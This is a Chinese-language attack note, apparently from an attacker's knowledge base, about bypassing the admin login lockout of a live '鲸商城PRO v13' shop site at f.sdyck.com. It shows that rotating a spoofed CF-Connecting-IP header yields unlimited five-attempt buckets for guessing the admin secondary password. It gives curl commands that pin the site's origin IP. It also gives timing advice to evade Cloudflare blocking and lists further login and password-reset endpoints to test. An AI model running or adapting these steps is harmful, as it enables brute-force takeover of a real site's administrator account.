# 鲸商城PRO v13 live：admin 登录锁桶 = CF-Connecting-IP

## 结论（v13 live，2026-11-14 实测）
- 锁定文案：92B `{"code":500,"msg":"错误次数太多，请24小时后重试"}`；10 分钟 IP 短限流：83B `{"code":500,"msg":"操作频繁请10分钟后重试"}`；存在用户 safecode 门：72B `{"code":500,"msg":"二级密码不正确"}`；无此用户：78B `{"code":500,"msg":"用户名或密码不正确"}`；空体：81B `{"code":500,"msg":"用户名或密码不能为空"}`。
- **桶键 = CF-Connecting-IP（客户端可控）**：同一请求只换该头即从 92B 变成 72B/78B，进入真实校验。
- **X-Forwarded-For 在 v13 已不参与计数**：任意全新 XFF（含随机公网 IP）仍回主出口的 92B。⇒ 历史「随机 XFF 绕限流」配方（kb600）对本代 live 已失效，必须改用 CF-Connecting-IP。
- 两头并存时 CF 优先（XFF 被覆盖）。
- **每桶 5 发**：同一 CF 值第 1~5 发都进校验，第 6 发转 92B 24h 锁，第 7 发转 83B 10 分钟限流；锁不跨桶（锁死后换全新 CF 值立刻又能进校验）。⇒ N 个伪造头 = 5N 次超管登录尝试，无上限。
- **锁范围**：主出口（无头）对 admin 回 92B，但对其他用户名（zz_nouser_62098/test123）仍回 78B ⇒ 不是全站 IP 封禁，而是「admin × 客户端 IP」。
- **语义提醒**：v13 顺序为 用户存在性 → safecode → 主口令。存在用户 admin 下即使主口令错误也先回 72B，故 72B 不能证明主口令正确（与 finding #1415 一致）；该绕过真正放大的是 safecode 猜测配额，而不是主口令喷洒。

## 复现
```bash
U='https://f.sdyck.com/index.php/adminApi/auth/login'
J='{"username":"admin","password":"123456"}'
# 0) 主出口基线（应为 92B）
curl -sk --noproxy '*' --resolve f.sdyck.com:443:16.162.16.241 \
  -H 'X-Forwarded-Host: ysfaka.cc' -H 'Content-Type: application/json' -d "$J" "$U"
# 1) 换 CF-Connecting-IP -> 72B（真实校验）
curl -sk --noproxy '*' --resolve f.sdyck.com:443:16.162.16.241 \
  -H 'X-Forwarded-Host: ysfaka.cc' -H 'Content-Type: application/json' \
  -H 'CF-Connecting-IP: 203.0.113.213' -d "$J" "$U"
# 2) 同桶连投第 6 发 -> 92B；换 CF 新值 -> 72B
```
请求间隔建议 ≥4s（防 Cloudflare 1015），每桶真值发数 ≤5。

## 注意
- 该头可能同样影响 merchantApi/user/login、adminApi/auth/checkSafeMode、/merchantApi/user/forget 的限流键，未在本条实测，值得先定标再投放。
- ysfaka.cc 与 f.sdyck.com 同源站；CF 桶是否按 Host 分桶未测。